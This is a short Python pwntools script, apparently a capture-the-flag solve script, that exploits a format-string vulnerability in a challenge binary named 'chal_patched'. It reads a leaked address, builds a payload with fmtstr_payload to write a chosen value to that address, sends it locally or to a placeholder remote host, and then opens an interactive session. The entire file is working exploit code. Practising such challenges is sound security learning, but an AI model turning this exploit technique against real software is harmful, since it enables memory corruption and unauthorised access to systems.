#!/usr/bin/env python3

from pwn import *

exe = ELF("./chal_patched")

context.binary = exe


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("addr", 1337)

    return r


def main():
    r = conn()

    # good luck pwning :)
    offset = 6
    r.recvuntil(b': ')
    nam_addr = int(r.recvline().strip(), 16)


    payload = b"%8c%7$na" + p64(nam_addr) 
    payload = fmtstr_payload(offset,
                             {nam_addr: 2200},
                            numbwritten=0
                             )
    print(payload)
    print(len(payload))
    r.sendline(payload)



    r.interactive()


if __name__ == "__main__":
    main()
